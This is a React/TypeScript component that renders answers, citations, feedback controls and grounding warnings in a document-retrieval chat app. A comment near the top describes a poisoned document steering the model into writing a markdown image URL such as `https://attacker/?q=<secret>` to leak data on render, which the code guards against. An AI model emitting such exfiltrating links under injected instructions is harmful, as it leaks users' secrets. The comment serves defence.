import { memo, useEffect, useMemo, useRef, useState } from 'react';
import type { FlaggedSentence } from '../api/client';
import type { Components } from 'react-markdown';
import type {
  LlmProvider,
  AnswerFormat,
  CitationResponse,
  DocumentTask,
  FeedbackKind,
  FeedbackRating,
  PassageNarrowing,
  SummaryCoverage,
  TimingsResponse,
} from '../api/types';
import type { SourceChange } from '../utils/citationFreshness';
import { copyText } from '../utils/clipboard';
import { formatTurnTime, withCitationFootnotes } from '../utils/exportChat';
import { UNBACKED_HREF, citationNumberFromHref, linkCitations, markUnbacked } from '../utils/citations';
import { usePreviewTrigger } from '../hooks/usePreviewTrigger';
import { pageLabel } from '../utils/pages';
import { useMarkdownRenderer } from './markdownLoader';
import ExternalLink from './chat/ExternalLink';
import { MARKDOWN_COMPONENTS } from './chat/markdownComponents';
import StreamingSkeleton from './StreamingSkeleton';
import AnswerFlags from './chat/AnswerFlags';
import WhyThisAnswer from './chat/WhyThisAnswer';
import AnswerVersions from './chat/AnswerVersions';
import ReformatMenu, { type ReformatStyle } from './chat/ReformatMenu';
import AnswerSources from './chat/AnswerSources';
import QuestionTurn from './chat/QuestionTurn';
import { type AskAgain, askAgain } from './chat/askAgain';
import { quotesOf } from './chat/quotes';
import { STREAMING_STAGE_LABELS } from '../utils/stages';
import './ChatMessage.css';
import { formatCost } from '../utils/cost';
import { spansWorkspaces } from '../utils/savedCheck';

// Answers quote retrieved documents, and a poisoned document can steer the model into
// writing `![](https://attacker/?q=<secret>)` — which the browser would fetch the moment
// it rendered, no click needed. Show the alt text instead of loading anything.
//
// Headings move down to h3-h6: an answer's "# Summary" sat as a second <h1> under the
// conversation title's, and screen-reader heading navigation treated each answer's
// headings as top-level sections of the page.
/** An inline [n] marker: previews its source on hover or focus, opens it on click. */
function InlineCitation({
  number,
  source,
  onOpen,
  onHoverStart,
  onHoverEnd,
}: {
  number: number;
  source: CitationResponse;
  onOpen: () => void;
  onHoverStart: () => void;
  onHoverEnd?: () => void;
}) {
  const trigger = usePreviewTrigger({ onOpen, onHoverStart, onHoverEnd });
  return (
    <button
      type="button"
      className="chat-message__cite"
      {...trigger}
      aria-label={`Source ${number}: ${source.filename}, ${pageLabel(source.page, source.page_end).replace('p.', 'page ')}`}
      data-testid="inline-citation"
    >
      {number}
    </button>
  );
}

// Error turns created before this page load are history, not news: announcing each one
// as an alert on every conversation switch or reload read out stale failures.
const SESSION_STARTED_AT = Date.now();
// Error turns already announced this session: the thread remounts per conversation, and
// switching back re-announced every error in it.
const announcedErrors = new Set<string>();

/** Whether an error turn mounting now should be announced (once, and only if new). */
function announceOnce(turn: ChatTurn): boolean {
  if (turn.role !== 'error' || turn.timestamp < SESSION_STARTED_AT) return false;
  if (announcedErrors.has(turn.id)) return false;
  announcedErrors.add(turn.id);
  return true;
}

export interface FeedbackPayload {
  turnId: string;
  rating: FeedbackRating;
  question: string;
  answerExcerpt: string;
  citedFilenames: string[];
  traceId: string | null;
  kind: FeedbackKind;
  /** A rating of one cited source (its number) rather than of the whole answer. */
  citationSourceNumber?: number;
}

export interface ChatTurn {
  id: string;
  role: 'user' | 'assistant' | 'error';
  content: string;
  // An answer the reader saved (☆), listed under "Saved" in the conversation list.
  saved?: boolean;
  sources: CitationResponse[];
  timestamp: number;
  timings: TimingsResponse | null;
  traceId: string | null;
  // The question that produced this turn — set on error turns only, so a failed
  // question's text isn't lost and can be resubmitted via the Retry button.
  question?: string;
  // The rating given to this answer, kept on the turn so it survives a reload.
  feedback?: FeedbackRating;
  // Stopped by the user partway: the content is a fragment, not the whole answer.
  stopped?: boolean;
  // Cut off by a failed connection partway: also a fragment (the error turn after it
  // carries the Retry).
  incomplete?: boolean;
  // Served from the server's answer cache rather than generated for this question.
  cached?: boolean;
  // The model that was asked (absent on answers saved before this was recorded).
  model?: string;
  // The server said the documents don't answer it (answer_status insufficient_context
  // or no_context): still an answer, shown with a "not found" flag.
  notFound?: boolean;
  /** Not found because its documents or tags match nothing indexed (a typo'd name). */
  emptyScope?: boolean;
  // The answer cites none of its sources (answer_status uncited): worth checking.
  uncited?: boolean;
  // The provider stopped at the token limit, so the answer ends mid-way.
  truncated?: boolean;
  // The provider read far less of the prompt than was sent: cut to fit its window.
  promptCut?: boolean;
  // A cut-off answer whose trace the server no longer has: Continue isn't offered again.
  cannotContinue?: boolean;
  // Why the last Continue didn't work (this session only); the answer is as it was.
  continueFailed?: string;
  // The last Continue added nothing (the model wrote nothing new): another would most
  // likely do the same, so it isn't offered again.
  continueAddedNothing?: boolean;
  /** Regenerating this answer failed (why); it stays the answer. Not kept on reload. */
  regenerateFailed?: string;
  // A whole-document task (summary, comparison) rather than a question: on the user
  // turn that asked it, and on its error turn, so Retry and Regenerate repeat the task.
  task?: DocumentTask;
  // Where the question looked (picked passages, pages, a section): on the user turn and
  // its error turn, so Retry and Regenerate look there again.
  narrowing?: PassageNarrowing;
  // A summary that read only part of a long document (evenly spaced passages).
  coverage?: SummaryCoverage;
  // Questions the server suggests asking next (FOLLOWUPS_ENABLED).
  followups?: string[];
  // An answer to a question asked with the conversation as history (rated as a
  // "follow_up"; see FeedbackKind).
  followUp?: boolean;
  // Sources marked "not relevant" (their numbers), so each is rated once.
  irrelevantSources?: number[];
  // Best cross-encoder score among the candidates (0-1), for the weak-support badge.
  topRerankScore?: number;
  // The shape or language it was asked for (Reformat); Regenerate asks the same way.
  style?: AnswerStyle;
  // When someone marked it reviewed in the Needs review panel (epoch ms); an answer
  // written since (Regenerate, a restored version) is unreviewed again.
  reviewedAt?: number;
  // Ids of the answers this one replaced (Regenerate, Reformat): a link or a pinned
  // trace naming one of them finds this answer.
  previousIds?: string[];
  // The relevance bar it was answered under (the workspace's when it has one); the
  // weak-support badge is judged against it, else against the server's.
  rerankMinScore?: number;
  // No passage cleared the server's bar: answered from the closest ones, which the
  // model was told match only weakly.
  weakMatch?: boolean;
  // Tokens the provider reported for this answer.
  usage?: { prompt: number; completion: number; costUsd?: number };
  // A "not found" answer's passages: what the model read and found no answer in (text
  // left out; opened by chunk id).
  contextSources?: CitationResponse[];
  // The model cited nothing; its citations were added by matching its sentences to the
  // sources (the server's CITATION_RETRY_MODE).
  autoCited?: boolean;
  // Picked passages ("Ask about these") the answer went without: more than the
  // prompt had room for.
  passagesLeftOut?: number;
  /** Citing sentences no cited passage supports (no matching sentence in them). */
  unsupportedClaims?: number;
  /** Citing sentences stating a number none of their cited passages contains. */
  unsupportedNumbers?: number;
  /** A follow-up's rewrite into a standalone question: what was searched for. */
  searchedAs?: string;
  /** Sentences the passages it cites don't back (the server's self-check). */
  flaggedSentences?: FlaggedSentence[];
  /** The self-check ran: its list (with neighbour text, as the prompt had it) stands in
   *  for the older per-passage counts, which read only the cited passage itself. */
  selfChecked?: boolean;
  /** The reader's own note on a saved answer (Saved answers panel). */
  note?: string;
  // Asked within some documents or tags, not the whole corpus.
  scoped?: boolean;
  // Earlier answers to the same question, oldest first (Regenerate, Reformat keep them).
  versions?: AnswerVersion[];
}

/** An earlier answer kept on a regenerated one (utils/answerVersions). */
/** The shape or language an answer was asked for (Reformat), when not the default. */
export interface AnswerStyle {
  answerFormat?: AnswerFormat;
  answerLanguage?: string;
}

export interface AnswerVersion {
  content: string;
  sources: CitationResponse[];
  timestamp: number;
  model?: string;
  style?: AnswerStyle;
  /** The trace it was answered under (a pinned trace of it finds the answer now). */
  traceId?: string;
  /** What writing it used: still part of what the conversation cost. */
  usage?: { prompt: number; completion: number; costUsd?: number };
}

interface ChatMessageProps {
  turn: ChatTurn;
  engineerMode: boolean;
  /** Asked or answered while this conversation is open: it animates in (a conversation
   *  opened from the list shows at once, not every turn fading in together). */
  entering?: boolean;
  // Set only on the single turn actively streaming; undefined means "not this one".
  streamStage?: string;
  // The streaming turn's question was asked at this time (epoch ms): the wait shown.
  streamStartedAt?: number;
  // How long the local model should take to read the prompt, from the server.
  streamEtaMs?: number | null;
  currentModelLabel?: string;
  // `task`: the whole-document task the question was (a summary), repeated as one.
  onRetry?: AskAgain;
  // Regenerate skips the server's answer cache; onRetry is used when this is absent.
  onRegenerate?: AskAgain;
  // Edit a user turn and ask again (a fork — the original conversation is kept).
  onEditQuestion?: (turnId: string, question: string) => void;
  // The question a "Regenerate" click on this (assistant) turn should re-ask —
  // undefined on any turn that isn't a regenerate-able assistant answer. Computed by
  // ChatThread from array position; see precedingUserTurns there.
  regenerateQuestion?: string;
  // The task of that question, when it was a summary or comparison.
  regenerateTask?: DocumentTask;
  regenerateNarrowing?: PassageNarrowing;
  // Off (undefined/false) unless the server has AppSettings.feedback_enabled set —
  // sourced from PublicConfigResponse.feedback_enabled via App.tsx.
  feedbackEnabled?: boolean;
  // Presentational: ChatMessage reports what happened (rating + everything needed to
  // build the request) and leaves the actual POST /feedback call to the caller — see
  // FeedbackPayload above.
  onFeedback?: (payload: FeedbackPayload) => void;
  /** `highlights`: the cited passages to mark in the document (CitationResponse.spans). */
  onOpenSource?: (
    filename: string,
    chunkId: string,
    highlights?: string[],
    workspace?: string | null,
  ) => void;
  onCitationHover?: (citation: CitationResponse) => void;
  onCitationLeave?: () => void;
  // A question is in flight: Regenerate and Retry would be silently ignored by useChat.
  busy?: boolean;
  // Ask one of the turn's suggested follow-ups; set only on the latest answer.
  onAskFollowup?: (question: string) => void;
  // The last turn is this question with no answer after it (stopped before the first
  // frame, or a reload during retrieval): offer to ask it again.
  unanswered?: boolean;
  // An answer whose best passage scored under this reads as weakly supported (the
  // server's RERANK_MIN_SCORE plus a margin); undefined: no badge.
  weakSupportBelow?: number;
  // A "not found" answer's next steps: ask the question again over every document
  // (offered when it was asked within some), or look at the closest passages.
  onAskEverywhere?: (question: string) => void;
  onSearchPassages?: (question: string) => void;
  /** Says something on the thread's one status line (a message carries no live region). */
  onAnnounce?: (message: string) => void;
  /** Save or unsave this answer. */
  onToggleSaved?: (turnId: string, saved: boolean) => void;
  /** Whether a cited document was deleted or uploaded again after this answer. */
  sourceChangeOf?: (filename: string, answeredAtMs: number) => SourceChange | null;
  /** Copy a link back to this answer (it opens in this browser). */
  onCopyLink?: (turnId: string) => void;
  /** Share this answer by link (SHARES_ENABLED): a frozen copy others can open. */
  onShareLink?: (turnId: string) => void;
  /** Ask a next question within this answer's cited passages (they go to the basket). */
  onAskWithin?: (sources: CitationResponse[]) => void;
  /** Ask this answer's question again in another shape or language (Reformat). */
  onReformat?: (
    question: string,
    narrowing: PassageNarrowing | undefined,
    style: ReformatStyle,
    replaces: string,
  ) => void;
  /** Other models an answer can be asked again of (Reformat → "Ask …"). */
  otherProviders?: Array<{ id: LlmProvider; label: string }>;
  /** Ask for the rest of an answer cut off at the token limit (its trace's prompt). */
  onContinue?: (
    question: string,
    narrowing: PassageNarrowing | undefined,
    traceId: string,
    replaces: string,
  ) => void;
  /** This turn's position among the conversation's answers (1-based), for its label. */
  answerNumber?: number;
  /** Make one of this answer's earlier versions the answer again. */
  onUseVersion?: (turnId: string, index: number) => void;
}

/** What the reader should know about how an answer was grounded, in words: the flags
 *  above say it in one or two, as a tooltip a touch or keyboard user never sees. */
function groundingNotes(turn: ChatTurn): string[] {
  const notes: string[] = [];
  if (turn.emptyScope) {
    notes.push('None of the documents or tags this was limited to are indexed here — check the scope.');
  } else if (turn.notFound) {
    notes.push(
      turn.scoped
        ? 'Nothing in the selected documents answers this.'
        : 'Nothing in your documents answers this.',
    );
  } else if (turn.weakMatch) {
    notes.push(
      'No passage matched this question closely; the answer comes from the nearest ones — check it against its sources.',
    );
  }
  if (turn.uncited) notes.push('This answer cites none of its sources — check it against your documents.');
  if (turn.autoCited) {
    notes.push(
      "The model didn't cite its sources; the citations were added by matching its sentences to the passages.",
    );
  }
  if (turn.truncated) notes.push('The model reached its output limit and stopped mid-answer.');
  if (turn.cannotContinue) {
    notes.push("This answer can't be continued any more (the server no longer has its prompt). Regenerate asks it again.");
  } else if (turn.continueAddedNothing) {
    notes.push(
      'Continuing added nothing: the model wrote nothing new. Regenerate asks again; a higher output limit (LLM_MAX_TOKENS) lets it finish.',
    );
  } else if (turn.continueFailed) {
    notes.push(`Continuing didn't work: ${turn.continueFailed}`);
  }
  if (turn.regenerateFailed) {
    notes.push(`Asking again didn't work: ${turn.regenerateFailed}`);
  }
  if (turn.promptCut) {
    notes.push(
      "The model read only part of what it was sent (its context window is too small), so it may have missed its sources or its instructions — check this answer.",
    );
  }
  // The self-check's list says it sentence by sentence, reading what the model was
  // shown; the counts below, from the cited passage alone, contradicted it ("2 cited
  // sentences match nothing" over an answer whose every sentence it backed).
  if (turn.selfChecked) {
    // The list under the answer says it.
  } else if (turn.unsupportedNumbers) {
    const count = turn.unsupportedNumbers;
    notes.push(
      `${count === 1 ? 'One sentence states a number' : `${count} sentences state numbers`} ` +
        'that the passages it cites don’t contain — check the figures against the sources.',
    );
  } else if (turn.unsupportedClaims) {
    const count = turn.unsupportedClaims;
    notes.push(
      `${count === 1 ? 'One cited sentence matches' : `${count} cited sentences match`} ` +
        'nothing in the passages it cites — check it against the sources.',
    );
  }
  if (turn.passagesLeftOut) {
    const count = turn.passagesLeftOut;
    notes.push(
      `${count} of the passages you picked ${count === 1 ? "wasn't" : "weren't"} read: ` +
        'more than one answer has room for. Ask about fewer at a time.',
    );
  }
  return notes;
}

export type { AskAgain } from './chat/askAgain';

function formatDuration(totalMs: number): string {
  return `${(totalMs / 1000).toFixed(2)}s`;
}


/** The browser offers a share sheet (phones, Safari): a Share button is worth showing. */
function canShare(): boolean {
  return typeof navigator !== 'undefined' && typeof navigator.share === 'function';
}

function ChatMessage({
  turn,
  engineerMode,
  entering = false,
  streamStage,
  currentModelLabel,
  onRetry,
  onRegenerate,
  onEditQuestion,
  regenerateQuestion,
  regenerateTask,
  regenerateNarrowing,
  feedbackEnabled,
  onFeedback,
  onOpenSource,
  onCitationHover,
  onCitationLeave,
  busy = false,
  onAskFollowup,
  unanswered = false,
  weakSupportBelow,
  streamStartedAt,
  streamEtaMs,
  onAskEverywhere,
  onSearchPassages,
  onAnnounce,
  onToggleSaved,
  sourceChangeOf,
  answerNumber,
  onCopyLink,
  onShareLink,
  onAskWithin,
  onReformat,
  onContinue,
  otherProviders,
  onUseVersion,
}: ChatMessageProps) {
  const [copied, setCopied] = useState(false);
  const [copyFailed, setCopyFailed] = useState(false);
  // Sticky once set: a rating is a one-shot action, not a toggle — clicking again
  // would just resubmit the same signal, so the buttons disable after the first pick.
  // Seeded from the turn so a remount (reload, conversation switch) can't re-enable them.
  const [feedbackGiven, setFeedbackGiven] = useState<FeedbackRating | null>(turn.feedback ?? null);
  // An answer drawn from several workspaces ("Also search"): not continued or rated.
  const fromSeveralWorkspaces = spansWorkspaces(turn.sources);
  // Follows the turn when a rating that failed to send is taken back.
  useEffect(() => setFeedbackGiven(turn.feedback ?? null), [turn.feedback]);
  const copyTimerRef = useRef<ReturnType<typeof setTimeout> | undefined>(undefined);
  useEffect(() => () => clearTimeout(copyTimerRef.current), []);

  const submitFeedback = (rating: FeedbackRating) => {
    if (!regenerateQuestion || !onFeedback) return;
    setFeedbackGiven(rating);
    onFeedback({
      turnId: turn.id,
      rating,
      question: regenerateQuestion,
      answerExcerpt: turn.content,
      citedFilenames: [...new Set(turn.sources.map((source) => source.filename))],
      traceId: turn.traceId,
      // A summary's question is a label for the task; it was asked without history.
      kind: regenerateTask ? 'summary' : turn.followUp ? 'follow_up' : 'question',
    });
  };

  const markNotRelevant = (source: CitationResponse) => {
    if (!regenerateQuestion || !onFeedback) return;
    onFeedback({
      turnId: turn.id,
      rating: 'down',
      question: regenerateQuestion,
      answerExcerpt: turn.content,
      citedFilenames: [source.filename],
      traceId: turn.traceId,
      kind: regenerateTask ? 'summary' : turn.followUp ? 'follow_up' : 'question',
      citationSourceNumber: source.source_number,
    });
  };

  const settle = (ok: boolean) => {
    clearTimeout(copyTimerRef.current);
    // The label change alone wasn't announced: it is the only sign the copy worked.
    onAnnounce?.(ok ? 'Answer copied.' : 'Copy failed.');
    if (ok) {
      setCopied(true);
      copyTimerRef.current = setTimeout(() => setCopied(false), 1500);
    } else {
      setCopyFailed(true);
      copyTimerRef.current = setTimeout(() => setCopyFailed(false), 1500);
    }
  };

  const [alerting] = useState(() => announceOnce(turn));
  const handleCopy = () => {
    // The answer's [n] markers would dangle without their sources, so the copy carries
    // them as footnotes — the same lines the Markdown export writes.
    void copyText(withCitationFootnotes(turn.content, turn.sources)).then(settle);
  };

  const selfCheckRef = useRef<HTMLDetailsElement | null>(null);
  const showFlagged = (text: string) => {
    const details = selfCheckRef.current;
    if (!details) return;
    details.open = true;
    const words = text.trim();
    const items = [...details.querySelectorAll<HTMLLIElement>('li[data-flagged]')];
    const item = items.find((li) => words && (li.textContent ?? '').includes(words)) ?? items[0];
    item?.scrollIntoView?.({ block: 'nearest' });
    item?.focus();
  };
  const showSkeleton = streamStage !== undefined && turn.content === '';
  const Markdown = useMarkdownRenderer();
  // [n] markers become buttons that open (and on hover preview) the source they cite.
  const markdownComponents = useMemo<Components>(() => {
    const byNumber = new Map(turn.sources.map((source) => [source.source_number, source]));
    return {
      ...MARKDOWN_COMPONENTS,
      a: ({ href, children }) => {
        if (href === UNBACKED_HREF) {
          return (
            <mark className="chat-message__unbacked" title="No passage it cites backs this" data-testid="answer-unbacked">
              {/* Clicked: the self-check's own line for it, opened and in view. */}
              <button
                type="button"
                className="chat-message__unbacked-link"
                onClick={(event) => showFlagged(event.currentTarget.textContent ?? '')}
              >
                {children}
              </button>
              {/* The highlight and its title reach neither a screen reader nor a touch. */}
              <span className="visually-hidden"> (not backed by its cited passages)</span>
            </mark>
          );
        }
        const number = citationNumberFromHref(href);
        if (number === null) return <ExternalLink href={href}>{children}</ExternalLink>;
        const source = byNumber.get(number);
        if (!source) return <>[{number}]</>;
        return (
          <InlineCitation
            number={number}
            source={source}
            onOpen={() => onOpenSource?.(source.filename, source.chunk_id, quotesOf(source), source.workspace)}
            onHoverStart={() => onCitationHover?.(source)}
            onHoverEnd={onCitationLeave}
          />
        );
      },
    };
  }, [turn.sources, onOpenSource, onCitationHover, onCitationLeave]);
  const linkedContent = useMemo(() => {
    const highest = turn.sources.reduce((max, source) => Math.max(max, source.source_number), 0);
    // The self-check's flagged sentences marked where they stand (and listed below).
    // Not while it is being continued: the list the marks lead to isn't shown then.
    const flagged =
      streamStage === undefined ? (turn.flaggedSentences ?? []).map((item) => item.sentence) : [];
    return linkCitations(flagged.length ? markUnbacked(turn.content, flagged) : turn.content, highest);
  }, [turn.content, turn.sources, turn.flaggedSentences, streamStage]);
  const timings = turn.timings;
  const showMeta = engineerMode && turn.role === 'assistant' && !showSkeleton && timings !== null;

  return (
    <div
      className={`chat-message${entering ? ' chat-message--new' : ''}${
        streamStage !== undefined && !showSkeleton ? ' chat-message--streaming' : ''
      }`}
      data-testid="chat-message"
      data-role={turn.role}
      data-turn-id={turn.id}
      // Jump points for screen readers (and j/k): each question and answer is one.
      role="article"
      tabIndex={-1}
      aria-label={
        turn.role === 'user'
          ? 'Question'
          : turn.role === 'assistant'
            ? `Answer${answerNumber ? ` ${answerNumber}` : ''}${turn.saved ? ', saved' : ''}`
            : 'Error'
      }
    >
      {turn.role === 'user' && (
        <QuestionTurn turn={turn} busy={busy} unanswered={unanswered} onRetry={onRetry} onEditQuestion={onEditQuestion} />
      )}

      {turn.role === 'assistant' && (
        <div className="chat-message__row">
          <span className="chat-message__gutter chat-message__gutter--answer" aria-hidden="true">
            A
          </span>
          <div className="chat-message__answer" dir="auto">
            {showSkeleton ? (
              <StreamingSkeleton stage={streamStage} startedAt={streamStartedAt} etaMs={streamEtaMs} />
            ) : (
              <div className="chat-message__markdown">
                {Markdown ? (
                  <Markdown
                    text={linkedContent}
                    components={markdownComponents}
                    streaming={streamStage !== undefined}
                  />
                ) : (
                  // The raw answer, not linkedContent: its citation links would show as
                  // "[1](#docrag-cite-1)" until the renderer arrives.
                  <p className="chat-message__plain">{turn.content}</p>
                )}
              </div>
            )}
            {/* A stage after the text has started (checking citations): a whole extra
                generation on a local model, with the answer otherwise sitting still. */}
            {streamStage !== undefined && !showSkeleton && !STREAMING_STAGE_LABELS.has(streamStage) && (
              <div className="chat-message__stage" data-testid="chat-message-stage">
                <span className="chat-message__stage-spinner" aria-hidden="true" />
                {streamStage}
              </div>
            )}
            <div className="chat-message__meta-row">
              <AnswerFlags turn={turn} weakSupportBelow={weakSupportBelow} />
              <time
                className="chat-message__timestamp mono"
                dateTime={new Date(turn.timestamp).toISOString()}
              >
                {formatTurnTime(turn.timestamp)}
              </time>
              {turn.content && (
                <button
                  type="button"
                  className="chat-message__copy"
                  onClick={handleCopy}
                  data-testid="chat-message-copy"
                >
                  {copied ? 'Copied' : copyFailed ? 'Copy failed' : 'Copy'}
                </button>
              )}
              {turn.content && !streamStage && canShare() && (
                <button
                  type="button"
                  className="chat-message__copy"
                  onClick={() =>
                    void navigator
                      .share({ text: withCitationFootnotes(turn.content, turn.sources) })
                      .catch(() => undefined)
                  }
                  title="Share this answer with its sources (the system share sheet)"
                  data-testid="chat-message-share"
                >
                  Share
                </button>
              )}
              {turn.content && onCopyLink && !streamStage && (
                <button
                  type="button"
                  className="chat-message__copy"
                  onClick={() => onCopyLink(turn.id)}
                  title="A link back to this answer (opens in this browser)"
                  data-testid="chat-message-link"
                >
                  Link
                </button>
              )}
              {turn.content && onShareLink && !streamStage && (
                <button
                  type="button"
                  className="chat-message__copy"
                  onClick={() => onShareLink(turn.id)}
                  title="A link others with a key for this workspace can open: a copy of this answer and its sources"
                  data-testid="chat-message-share-link"
                >
                  Share link
                </button>
              )}
              {onAskWithin && !streamStage && turn.sources.length > 0 && (
                <button
                  type="button"
                  className="chat-message__copy"
                  onClick={() => onAskWithin(turn.sources)}
                  title="Put this answer’s cited passages in the basket and ask about only them"
                  data-testid="chat-message-ask-within"
                >
                  Ask within these sources
                </button>
              )}
              {turn.content && onToggleSaved && !streamStage && !turn.incomplete && (
                <button
                  type="button"
                  className="chat-message__copy"
                  aria-pressed={turn.saved ? 'true' : 'false'}
                  onClick={() => {
                    onToggleSaved(turn.id, !turn.saved);
                    onAnnounce?.(turn.saved ? 'Answer unsaved.' : 'Answer saved.');
                  }}
                  title={turn.saved ? 'Saved — listed under Saved in the conversations' : 'Save this answer'}
                  data-testid="chat-message-save"
                >
                  {turn.saved ? '★ Saved' : '☆ Save'}
                </button>
              )}
              {turn.content && regenerateQuestion && onRetry && !streamStage && !turn.incomplete && (
                <button
                  type="button"
                  className="chat-message__regenerate"
                  aria-disabled={busy || undefined}
                  onClick={() =>
                    !busy &&
                    askAgain(
                      onRegenerate ?? onRetry,
                      regenerateQuestion,
                      regenerateTask,
                      regenerateNarrowing,
                      onRegenerate ? turn.id : undefined,
                    )
                  }
                  data-testid="chat-message-regenerate"
                >
                  Regenerate
                </button>
              )}
              {/* Cut off at the token limit, stopped, or broken off: the rest, from the
                  same prompt (its trace; a server that can't refuses, and the button goes). */}
              {turn.content &&
                (turn.truncated || turn.stopped || turn.incomplete) &&
                !turn.cannotContinue &&
                !fromSeveralWorkspaces &&
                !turn.continueAddedNothing &&
                turn.traceId &&
                regenerateQuestion &&
                onContinue &&
                !regenerateTask &&
                !streamStage && (
                  <button
                    type="button"
                    className="chat-message__regenerate"
                    aria-disabled={busy || undefined}
                    onClick={() =>
                      !busy &&
                      turn.traceId &&
                      onContinue(regenerateQuestion, regenerateNarrowing, turn.traceId, turn.id)
                    }
                    title="Ask the model for the rest of this answer"
                    data-testid="chat-message-continue"
                  >
                    Continue
                  </button>
                )}
              {turn.content &&
                regenerateQuestion &&
                onReformat &&
                !regenerateTask &&
                !streamStage &&
                !turn.incomplete && (
                  <ReformatMenu
                    disabled={busy}
                    providers={otherProviders}
                    onReformat={(style) =>
                      onReformat(regenerateQuestion, regenerateNarrowing, style, turn.id)
                    }
                  />
                )}
              {/* Not on a stopped answer: rating a fragment sent a misleading row. */}
              {/* Nor on one from several workspaces: its text would be kept in one. */}
              {turn.content &&
                feedbackEnabled &&
                !fromSeveralWorkspaces &&
                regenerateQuestion &&
                onFeedback &&
                !streamStage &&
                !turn.incomplete &&
                !turn.stopped && (
                <div className="chat-message__feedback" role="group" aria-label="Rate this answer">
                  <button
                    type="button"
                    className="chat-message__feedback-btn"
                    aria-pressed={feedbackGiven === 'up'}
                    aria-label="Helpful"
                    title="Helpful"
                    aria-disabled={feedbackGiven !== null || undefined}
                    onClick={() => feedbackGiven === null && submitFeedback('up')}
                    data-testid="chat-message-feedback-up"
                  >
                    <span aria-hidden="true">{feedbackGiven === 'up' ? '▲' : '△'}</span>
                  </button>
                  <button
                    type="button"
                    className="chat-message__feedback-btn"
                    aria-pressed={feedbackGiven === 'down'}
                    aria-label="Not helpful"
                    title="Not helpful"
                    aria-disabled={feedbackGiven !== null || undefined}
                    onClick={() => feedbackGiven === null && submitFeedback('down')}
                    data-testid="chat-message-feedback-down"
                  >
                    <span aria-hidden="true">{feedbackGiven === 'down' ? '▼' : '▽'}</span>
                  </button>
                </div>
              )}
            </div>
            {!streamStage && turn.searchedAs && (
              <p className="chat-message__searched-as mono" data-testid="chat-message-searched-as">
                Searched as: <span dir="auto">{turn.searchedAs}</span>
              </p>
            )}
            {!streamStage && turn.flaggedSentences && turn.flaggedSentences.length > 0 && (
              <details className="chat-message__notes" data-testid="answer-self-check" ref={selfCheckRef}>
                <summary>
                  {turn.flaggedSentences.length === 1
                    ? 'One sentence isn’t backed by the passages it cites'
                    : `${turn.flaggedSentences.length} sentences aren’t backed by the passages they cite`}
                </summary>
                <ul>
                  {turn.flaggedSentences.map((flagged, index) => (
                    <li key={index} dir="auto" data-flagged={index} tabIndex={-1}>
                      “{flagged.sentence}”
                      {flagged.status === 'numbers_differ'
                        ? ` — the passages don’t state ${flagged.missingNumbers?.join(', ') || 'its numbers'}`
                        : ' — no passage says this'}
                    </li>
                  ))}
                </ul>
              </details>
            )}
            {!streamStage && groundingNotes(turn).length > 0 && (
              <div className="chat-message__notes" data-testid="chat-message-notes">
                <p>{groundingNotes(turn).join(' ')}</p>
                {turn.notFound && regenerateQuestion && !regenerateTask && (
                  <div className="chat-message__note-actions">
                    {turn.scoped && onAskEverywhere && (
                      <button
                        type="button"
                        className="chat-message__action"
                        aria-disabled={busy || undefined}
                        onClick={() => !busy && onAskEverywhere(regenerateQuestion)}
                        data-testid="chat-message-ask-everywhere"
                      >
                        Ask across all documents
                      </button>
                    )}
                    {onSearchPassages && (
                      <button
                        type="button"
                        className="chat-message__action"
                        onClick={() => onSearchPassages(regenerateQuestion)}
                        data-testid="chat-message-search-passages"
                      >
                        Search the passages
                      </button>
                    )}
                  </div>
                )}
              </div>
            )}
            {turn.versions && turn.versions.length > 0 && !streamStage && (
              <AnswerVersions
                versions={turn.versions}
                current={turn.content}
                onUse={onUseVersion && !busy ? (index) => onUseVersion(turn.id, index) : undefined}
                components={MARKDOWN_COMPONENTS}
                onOpenSource={
                  onOpenSource
                    ? (filename, chunkId, workspace) => onOpenSource(filename, chunkId, undefined, workspace)
                    : undefined
                }
              />
            )}
            <AnswerSources
              turn={turn}
              busy={busy}
              onOpenSource={onOpenSource}
              onCitationHover={onCitationHover}
              onCitationLeave={onCitationLeave}
              sourceChangeOf={sourceChangeOf}
              onNotRelevant={
                feedbackEnabled && onFeedback && regenerateQuestion && !streamStage
                  ? markNotRelevant
                  : undefined
              }
              onAskWithout={
                regenerateQuestion && onRetry && !regenerateTask && !streamStage && !turn.incomplete
                  ? (source) =>
                      askAgain(onRegenerate ?? onRetry, regenerateQuestion, undefined, {
                        ...regenerateNarrowing,
                        exclude_chunk_ids: [
                          ...(regenerateNarrowing?.exclude_chunk_ids ?? []),
                          source.chunk_id,
                        ].slice(-100),
                      })
                  : undefined
              }
            />
            {turn.followups && onAskFollowup && !streamStage && (
              <div className="chat-message__followups" role="group" aria-label="Suggested follow-up questions">
                {turn.followups.map((question) => (
                  <button
                    key={question}
                    type="button"
                    className="chat-message__followup"
                    aria-disabled={busy || undefined}
                    onClick={() => !busy && onAskFollowup(question)}
                    data-testid="chat-message-followup"
                  >
                    {question}
                  </button>
                ))}
              </div>
            )}
            {!engineerMode && !showSkeleton && streamStage === undefined && turn.content && !turn.incomplete && (
              <WhyThisAnswer turn={turn} weakSupportBelow={weakSupportBelow} />
            )}
            {showMeta && timings && (
              <div className="chat-message__engineer-meta mono">
                <span>{formatDuration(timings.total_ms)}</span>
                {(turn.model ?? currentModelLabel) && <span>{turn.model ?? currentModelLabel}</span>}
                {turn.usage && (
                  <span data-testid="chat-message-usage">
                    {turn.usage.prompt + turn.usage.completion} tokens
                    {turn.usage.costUsd !== undefined ? ` · ${formatCost(turn.usage.costUsd)}` : ''}
                  </span>
                )}
              </div>
            )}
          </div>
        </div>
      )}

      {turn.role === 'error' && (
        <div className="chat-message__row">
          <span className="chat-message__gutter chat-message__gutter--error" aria-hidden="true">
            !
          </span>
          <div
            className="chat-message__error"
            role={alerting ? 'alert' : undefined}
          >
            {turn.content}
            {turn.question && onRetry && (
              <button
                type="button"
                className="chat-message__retry"
                aria-disabled={busy || undefined}
                onClick={() => !busy && askAgain(onRetry, turn.question!, turn.task, turn.narrowing)}
                data-testid="chat-message-retry"
              >
                Retry
              </button>
            )}
          </div>
        </div>
      )}
    </div>
  );
}

// Default shallow-compare memo is sufficient: `turn` keeps referential identity for
// every turn except the one an update actually targets (see useChat's
// updateAssistantTurn), and the callback props are stabilized at their App.tsx source
// (askQuestion, onOpenSource, onCitationLeave) or are native useState setters
// (onCitationHover). Without this, every prior answer's ReactMarkdown re-parses on
// every SSE delta of the currently streaming turn — cost scales with conversation
// length instead of staying O(1).
export default memo(ChatMessage);
